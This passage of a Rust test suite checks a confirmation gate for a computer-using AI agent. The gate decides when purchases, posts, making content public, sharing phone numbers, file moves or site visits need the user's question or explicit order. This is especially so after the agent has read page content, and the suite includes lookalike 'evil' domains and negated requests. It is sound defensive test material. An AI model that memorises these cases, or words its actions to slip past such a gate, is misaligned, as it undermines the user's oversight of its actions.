        all_go(titles.map(|title| on_page(role, title)));
    }
    all_ask(
        [
            "Buy now",
            "Book",
            "Buy running shoes",
            "Place your order and pay",
            "Buy now and pay in three months",
            "Buy it with one click and get it on Monday",
            "Send this message to everyone in the group",
            "Post your comment to all of your followers",
            "Buy for $20 with free delivery on Monday",
            "Buy 3 tickets to Pune for \u{20b9}900 in total",
            "Delete photos older than a year from all devices",
            "Pay for running shoes online in three parts",
            "Yes, buy running shoes online at best prices",
            "Confirm and book flights to Goa on Monday",
            "Unsubscribe from all emails sent by Example Shop",
            "Accept the invitation from Kim Miller to the team",
            "Send a copy of the invoice to Kim Miller",
            "Vote for Kim Miller as speaker of the month",
            "Follow Sam Miller and get a mail for each post",
        ]
        .map(|name| on_page(Role::Link, name)),
    );
    // A button does what it says, however long that is.
    all_ask(titles[..3].iter().map(|title| on_page(Role::Button, title)));
}

#[test]
fn an_app_called_by_its_short_name_takes_the_text() {
    let letter = "Dear Sam,\n\nthank you.";
    let writes = |app: &str, id: &str, text: &str, words: &str| {
        let case = typing(Role::TextArea, "", text).app(app, id);
        let case = case.after_reading_in("news.example.com").said(words);
        (format!("{app}: {words}"), case)
    };
    let word = |words: &str| writes("Example Word", "com.example.word", "Dear Sam", words);
    all_go([
        word("write a letter to Sam in Word"),
        word("open Word and write to Sam"),
        word("write it into Word, please"),
        writes(
            "TextEdit",
            "com.apple.TextEdit",
            letter,
            "write a letter to Sam in text edit",
        ),
        writes(
            "Example Word",
            "com.microsoft.Word",
            letter,
            "write a letter to Sam in Word",
        ),
    ]);
    all_need_an_order([
        word("write a letter to Sam"),
        word("tell Sam a word"),
        word("in other words, write to Sam"),
        word("write a letter to Sam, but not in Word"),
        writes(
            "Example Chat",
            "com.example.chat",
            "Dear Sam",
            "look what Sam said in chat",
        ),
        writes(
            "Example Messages",
            "com.example.messages",
            "Dear Sam",
            "sum up what is in messages",
        ),
        // A name of a site is more than a word in its title.
        (
            "page".into(),
            word("write a letter to Sam in Word")
                .1
                .on("https://word.example.org/"),
        ),
    ]);
    // Somebody's own data still needs the whole name.
    all_need_an_order([(
        "secret".into(),
        word("put my card number in Word").1.secret(),
    )]);
    // One yes counts for the whole letter in an app that keeps it, and nowhere else.
    let agreed = |app: &str, id: &str| {
        writes(app, id, letter, "write a letter to Sam")
            .1
            .agreed_to_type(id)
    };
    assert_eq!(agreed("TextEdit", "com.apple.TextEdit").answer(), "go");
    all_ask([("chat".into(), agreed("Chat", "com.example.chat"))]);
}

#[test]
fn days_and_months_in_a_date_picker_do_not_ask() {
    let picker = |name: &str, texts: &[&str]| {
        let case = button(name)
            .on("https://trips.example.com/")
            .around(texts)
            .certain();
        (format!("{name} {texts:?}"), case)
    };
    let march = ["March 2027", "Mo", "Tu", "15", "20"];
    let names = [
        "15",
        "Friday, March 15, 2027",
        "15 March 2027, selected",
        "Fri 15",
        "March",
        "2027",
        "15th",
        "Next month",
        "Next year",
        "Next week",
        "Today",
    ];
    all_go(names.map(|name| picker(name, &march)));
    let warns = ["This will cancel your booking."];
    all_ask(["15", "Friday, March 15, 2027", "Next month"].map(|name| picker(name, &warns)));
    all_need_an_order([
        picker("15", &["How many tickets?", "15", "20"]),
        picker("15", &["Amount", "15", "20"]),
        picker("45", &march),
        picker("March 15, $200", &march),
        picker(
            "Friday, March 15, 2027",
            &["Move your appointment?", "Friday, March 15, 2027"],
        ),
        picker("Next step", &["March 2027"]),
        picker("March to the bank", &march),
    ]);
}

#[test]
fn signs_that_everybody_knows_are_names() {
    let trips = "https://trips.example.com/";
    let sign = |name: &str, texts: &[&str]| (name.to_owned(), button(name).on(trips).around(texts));
    let signs = [
        "+", "\u{2212}", "-", "\u{d7}", "\u{203a}", "\u{2039}", "\u{2192}", "\u{25b6}",
    ];
    all_go(signs.map(|name| sign(name, &["Adults", "1", name])));
    all_go(signs.map(|name| (name.into(), button(name).on(trips))));
    all_go([("row".into(), button("+").on(trips).row("Adults 1"))]);
    let warns = ["This will cancel your booking."];
    all_ask(signs.map(|name| (name.into(), sign(name, &warns).1.certain())));
    // Beside a filled field an arrow sends. In a row a cross removes it, and a plus adds the person in it.
    let written = |name| button(name).on(CHAT).fields(&[("Message", "Lunch?")]);
    all_ask(["\u{2191}", "\u{2192}", "\u{27a4}"].map(|name| (name.into(), written(name))));
    all_need_an_order([
        ("remove".into(), button("\u{d7}").on(SHOP).row("Red shoes")),
        ("follow".into(), button("+").on(CHAT).row("Kim Miller")),
        ("nothing".into(), button("").on(trips)),
        ("dots".into(), button("...").on(trips)),
    ]);
    all_ask([("bin".into(), button("\u{1f5d1}").on(trips))]);
    // A person has to see what it is about.
    assert_eq!(
        button("\u{1f5d1}").on(trips).answer(),
        "ask: Press \u{201c}\u{1f5d1}\u{201d}?"
    );
    assert_eq!(
        button("").on(trips).answer(),
        "ask: Press a button without a name?"
    );
}

/// The file manager of the Mac cannot cut a file. It moves what was copied with these keys, and a yes is only worth something if
/// the question says so.
#[test]
fn the_question_before_files_are_moved_says_where_they_go() {
    let title = "ask: Move what you copied to \u{201c}Receipts\u{201d}?";
    let keys = |role| key("main alt v", role, "Documents").titled("Receipts");
    let move_here = |role| keys(role).app("Finder", "com.apple.finder");
    for role in [Role::List, Role::Row, Role::Group] {
        let known = move_here(role).means(&["Edit", "Move Item Here"]);
        let led = move_here(role).after_reading();
        let named = move_here(role).said("move letter.txt into Receipts");
        for case in [move_here(role), known, led, named] {
            assert_eq!(case.answer(), title, "{role:?}");
        }
    }
    // Everywhere else nobody knows what they do.
    for case in [
        keys(Role::List).app("Plans", "com.example.plans"),
        keys(Role::List).app("Files", "explorer.exe"),
        move_here(Role::List).dialog(&["Replace the file?"]),
        move_here(Role::TextField),
    ] {
        let answer = case.answer();
        assert!(answer.starts_with("ask: Press"), "{answer}");
    }
}

#[test]
fn a_copied_file_can_be_put_into_a_folder() {
    let paste = |role| {
        let case = key("main v", role, "Documents").app("Finder", "com.apple.finder");
        case.titled("Receipts").means(&["Edit", "Paste Item"])
    };
    let by_menu = || {
        menu(&["Edit", "Paste Item"])
            .app("Finder", "com.apple.finder")
            .titled("Receipts")
    };
    all_go([
        ("list".into(), paste(Role::List)),
        ("row".into(), paste(Role::Row)),
        ("group".into(), paste(Role::Group)),
        ("menu".into(), by_menu()),
        (
            "named".into(),
            paste(Role::List)
                .after_reading()
                .said("copy them into Receipts"),
        ),
        (
            "menu, named".into(),
            by_menu().after_reading().said("copy them into Receipts"),
        ),
    ]);
    all_need_an_order([
        (
            "led".into(),
            paste(Role::List).after_reading().said("tidy up"),
        ),
        (
            "menu, led".into(),
            by_menu().after_reading().said("tidy up"),
        ),
        (
            "page".into(),
            key("main v", Role::List, "Documents").on("https://drive.example.com/"),
        ),
    ]);
    all_ask([(
        "dialog".into(),
        paste(Role::List).dialog(&["Replace the file?"]),
    )]);
}

#[test]
fn return_in_a_search_searches_whatever_the_button_beside_it_is_called() {
    let shop = "https://shop.example.com/";
    let search = |button: &str| {
        let case = key("return", Role::TextField, "Search")
            .on(shop)
            .holding("red shoes");
        (button.to_owned(), case.presses(button))
    };
    all_go(
        [
            "",
            "Submit",
            "Go",
            "Search",
            "Submit search",
            "Find",
            "\u{1f50d}",
        ]
        .map(search),
    );
    all_go([("button".into(), button("Submit search").on(shop))]);
    let field = |name: &str| {
        let case = key("return", Role::TextField, name)
            .on(shop)
            .holding("red shoes");
        (name.to_owned(), case)
    };
    all_go(["Search messages", "Find in chat", "Filter comments"].map(field));
    all_ask(
        [
            "Message",
            "Search or write a message",
            "Search or send a comment",
        ]
        .map(field),
    );
    all_ask(["Send", "Buy now", "Delete", "Submit order", "Post"].map(search));
    let other = key("return", Role::TextField, "Your name")
        .on(shop)
        .holding("Sam");
    all_ask([("name".into(), other.presses("Submit"))]);
    all_ask([("form".into(), button("Submit").on(shop))]);
}

#[test]
fn a_yes_to_a_site_counts_with_and_without_www() {
    let opens = |address: &str, agreed: &str| {
        (
            address.to_owned(),
            open(address).after_reading().agreed(agreed),
        )
    };
    all_go([
        opens("https://www.example.com/", "example.com"),
        opens("https://example.com/", "www.example.com"),
    ]);
    let city = typing(Role::TextField, "City", "Pune")
        .on("https://www.example.com/")
        .after_reading();
    all_go([(
        "typed".into(),
        city.said("fill this in").agreed_to_type("example.com"),
    )]);
    all_need_an_order([
        opens("https://www.example.org/", "example.com"),
        opens("https://wwwexample.com/", "example.com"),
        opens("https://shop.example.com/", "example.com"),
    ]);
}

#[test]
fn whoever_lets_everybody_see_something_is_asked() {
    let page = "https://docs.example.com/";
    let choose = |role, name: &str| (name.to_owned(), press(role, name).on(page));
    let into = |name: &str| {
        let case = set(Role::PopUpButton, "Who can see this", name);
        (name.to_owned(), case.on(page))
    };
    let all = [
        "Public",
        "Everyone",
        "Anyone",
        "Public: anyone on the internet",
        "Everyone on the web",
    ];
    all_ask(all.map(|name| choose(Role::RadioButton, name)));
    all_ask(all.map(|name| choose(Role::MenuItem, name)));
    all_ask(all.map(into));
    let fewer = [
        "Only me",
        "Friends",
        "Private",
        "Public transport",
        "Everyday",
    ];
    all_go(fewer.map(|name| choose(Role::RadioButton, name)));
    all_go(["Only me", "Private"].map(into));
}

#[test]
fn a_title_about_editing_is_no_sign_that_something_is_not_saved() {
    let close = |title: &str| (title.to_owned(), button("Close").titled(title));
    all_go([
        close("How I edited my thesis"),
        close("Edited books - Library"),
    ]);
    all_ask([
        close("Budget \u{2014} Edited"),
        close("Budget (edited)"),
        close("Budget - Modified - Example Word"),
        close("Budget - not saved"),
        close("*Budget"),
    ]);
}

/// Many trackers and shared documents call the button below a comment like this, and everybody who follows it gets the text.
#[test]
fn a_comment_is_not_sent_unseen_whatever_the_button_is_called() {
    const TEXT: &str = "The report is wrong.";
    let ticket = "https://plans.example.com/ticket/12";
    let names = [
        "Save",
        "Add",
        "Update",
        "Done",
        "OK",
        "Create",
        "Enter",
        "Save changes",
        "Add now",
        "Save & close",
    ];
    let fields = [
        "Add a comment",
        "Comment",
        "Reply to Sam",
        "Message Sam",
        "Your answer",
        "Write a reply\u{2026}",
    ];
    all_ask(fields.iter().flat_map(|field| {
        names.map(|name| {
            (
                format!("{name}: {field}"),
                button(name).on(ticket).fields(&[(field, TEXT)]),
            )
        })
    }));
    all_ask(names.map(|name| {
        let app = button(name).app("Tickets", "com.example.tickets");
        (name.into(), app.fields(&[("Add a comment", TEXT)]).agent())
    }));
    let Verdict::Ask(question) = button("Save")
        .on(ticket)
        .fields(&[("Comment", TEXT)])
        .verdict()
    else {
        panic!("no question")
    };
    assert!(question.about.contains(TEXT), "{question:?}");
    // Nothing is written, it is about something else, or it stays on this computer.
    all_go(names.map(|name| {
        (
            name.into(),
            button(name).on(ticket).fields(&[("Add a comment", " ")]),
        )
    }));
    all_go(names.map(|name| {
        let fields = [("Title", "Broken door"), ("Search comments", "door")];
        (name.into(), button(name).on(ticket).fields(&fields))
    }));
    let note = button("Save").app("Texts", "com.apple.TextEdit");
    all_go([("a document".into(), note.fields(&[("Comment", TEXT)]))]);
    let other = ["Show more", "Bold", "Cancel", "Edit", "Attach"];
    all_go(other.map(|name| {
        (
            name.into(),
            button(name).on(ticket).fields(&[("Comment", TEXT)]),
        )
    }));
}

/// On sites for flats and cars, one press gives the seller the number of whoever is signed in.
#[test]
fn whatever_gives_away_a_number_shows_somebody_or_lets_somebody_in_asks() {
    let names = "\
        Get callback, Get a callback, Get a call back, I\u{2019}m interested, I am interested, Enquire now, Enquire, \
        Inquire now, Contact seller, Contact owner, Contact the owner, Contact agent, Get best price, Get latest price, \
        Get quote, Get a free quote, Get contact, Get phone number, Say congrats, Say congratulations, Turn on camera, \
        Turn on my camera, Start video, Start camera, Start my video, Enable camera, Turn on microphone, Let in, Let Sam in, \
        Let everyone in, Record meeting, Record this call, Add participants, Add people, Add members, Swipe to confirm, \
        Slide to confirm, Hold to confirm, Mark as received, Switch to annual, Switch to yearly billing, Switch to Premium, \
        Try for free, Try it for free, Try it free, Start for free, Unlink phone, Unlink this device, Open garage, \
        Open the garage door, Open gate, Disarm alarm";
    let on_page = |role, name: &str| {
        let case = press(role, name).on("https://homes.example.com/flat/12");
        let case = case.after_reading().said("show me flats in Pune");
        (format!("{role:?} {name}"), case)
    };
    for role in [Role::Button, Role::Link, Role::Text] {
        all_ask(names.split(',').map(|name| on_page(role, name.trim())));
    }
    let app = |name: &str| {
        (
            name.to_owned(),
            button(name).app("Home", "com.example.home"),
        )
    };
    all_ask(names.split(',').map(|name| app(name.trim())));
    let harmless = "\
        Contact us, Contact, Contacts, Contact support, Contact details, Get directions, Get started, Get help, \
        Get price history, Interested buyers, Best price, Price list, Say it again, Turn off camera, Switch camera, Stop video, \
        Mute, Camera settings, Start timer, Let it play, Record, Records, Meeting record, Add row, Add photo, \
        Swipe to see more, Mark as read, Mark as done, Switch to monthly view, Switch to dark mode, Switch to grid, Try again, \
        Free, Free games, Unlink, Open, Open houses, Gate 12, Callback URL, Phone numbers";
    for role in [Role::Button, Role::Link] {
        all_go(harmless.split(',').map(|name| on_page(role, name.trim())));
    }
}

/// Links often carry long names for people who cannot see the screen, and a page can choose one on purpose.
#[test]
fn a_long_name_alone_makes_no_title() {
    let on_page = |role, name: &str| {
        let case = press(role, name).on("https://shop.example.com/orders");
        (format!("{role:?} {name}"), case)
    };
    let orders = [
        "Order again from Example Kitchen with the same items",
        "Report post by Sam Miller to the moderators",
        "Order everything in the cart with the saved card",
        "Sell all shares of Example Ltd at market price",
        "Book appointment with Dr Miller on Friday March 15",
        "Buy Example Mug Blue 300 ml with saved card",
        "Buy Example Mug Blue online with the saved card",
        "Book a table at Example Kitchen online for Friday evening",
        "Order the same shoes online at best prices again",
        "Vote on the new plan for the town hall",
        "Apply for the job of a driver at Example Ltd",
        "Report of abuse by Sam Miller to the moderators",
    ];
    for role in [Role::Link, Role::Heading, Role::Text] {
        all_ask(orders.map(|name| on_page(role, name)));
    }
    let titles = [
        "Buy mugs online from all major makers in India",
        "Book cheap hotels in Goa at the lowest prices",
        "Order flowers online with free delivery in Pune",
        "Report of the committee on water in the north",
        "Rent or buy a flat in a large city",
        "Vote share of the parties in five states on Monday",
        "All about how to buy good shoes online",
    ];
    all_go(titles.map(|name| on_page(Role::Link, name)));
}

/// "Shoes without laces" says nothing about the site to look on.
#[test]
fn a_word_for_no_counts_only_for_what_it_is_about() {
    let site = |words: &str| {
        let case = open("https://www.example.com/").after_reading();
        (words.to_owned(), case.said(words))
    };
    all_go(
        [
            "open Example and look for shoes without laces",
            "open Example and look for shoes, but not sandals",
            "look for shoes without laces on the web, then open Example",
            "I can't find my shoes, open Example",
            "don't use the other shop, go to Example",
            "find shoes without laces and please open Example",
            "look for shoes without laces. Open Example.",
            "open Example instead",
            "don't open the mail but go to Example",
            "open Example and look for shoes that don't have laces",
            "don't open the mail, open Example instead",
        ]
        .map(site),
    );
    all_need_an_order(
        [
            "never open Example",
            "Do not open Example.",
            "look for shoes, but never open Example",
            "look for shoes without laces, but don't go to Example",
            "do not open the mail or go to Example",
            "do not open the mail and Example",
            "never go to the shop, the mail or go to Example",
            "find it without you go to Example",
            "open Example unless Sam calls",
            "open Example? No, don't",
            "open Example, or rather do not",
            "open Example. Do not touch it",
            "open Example and never go there",
            "go to Example, no, do not go to Example",
            "do not open the mail and go to Example",
        ]
        .map(site),
    );
    let note = |words: &str| {
        let case = typing(Role::TextArea, "", "Two eggs").app("Notes", "com.example.notes");
        (
            words.to_owned(),
            case.after_reading_in("example.com").said(words),
        )
    };
    all_go(
        [
            "find a pancake recipe without eggs and put it into Notes",
            "put a recipe into Notes that is not for children",
        ]
        .map(note),
    );
    all_need_an_order(
        [
            "find a recipe without eggs and do not put it into Notes",
            "look at Notes but do not write anything",
            "look at Notes, but don't change any of my words",
            "open Notes, but never add a new line",
            "look at Notes without changing anything",
            "look at Notes and try not to write a word",
            "do not open the mail and write into Notes",
            "never open the mail and then go into Notes",
            "don't open the mail, go into Notes or change a text",
            "don't open the mail, the chat and Notes",
            "look at Notes, but do not write into it",
            "open Notes and don't change",
            "never open Chat or Notes",
            "never touch Chat, Mail and Notes",
            "ask Dr. Miller, not Dr. Notes",
        ]
        .map(note),
    );
    // A translation that says no about it takes the name back, and one that says no about something else does not.
    let english = |words: &str| site("open Example").1.english(words);
    all_go([(
        "other".into(),
        english("Open Example and look for shoes without laces"),
    )]);
    all_need_an_order([
        ("no".into(), english("Do not open Example")),
        ("unclear".into(), english("Do not open the shop")),
    ]);
    // Somebody's own data and a form still need a request without any no in it.
    let secret = typing(Role::TextField, "Card number", "4711")
        .on("https://example.com/")
        .secret();
    all_need_an_order([(
        "secret".into(),
        secret.said("pay on example.com without the extra bag"),
    )]);
}

#[test]
fn a_site_called_by_its_name_may_open_its_first_page_in_any_form() {
    let opens = |address: &str| {
        let case = open(address)
            .after_reading()
            .said("open Example and look for red shoes");
        (address.to_owned(), case)
    };
    all_go(
        [
            "https://www.example.com/en/",
            "https://www.example.com/in",
            "https://example.com/en-in/",
            "https://example.com/index.html",
            "https://m.example.com/",
            "https://m.example.com/en/",
        ]
        .map(opens),
    );
    all_need_an_order(
        [
            "https://www.example.com/xy/",
            "https://www.example.com/en/4711",
            "https://www.example.com/en/buy",
            "https://www.example.com/en?ref=4711",
            "https://www.example.com/index.html#4711",
            "https://m.example.evil/",
            "https://m.evil.org/",
            "https://a.example.com/",
            "https://m.www.example.com.evil.org/",
        ]
        .map(opens),
    );
}
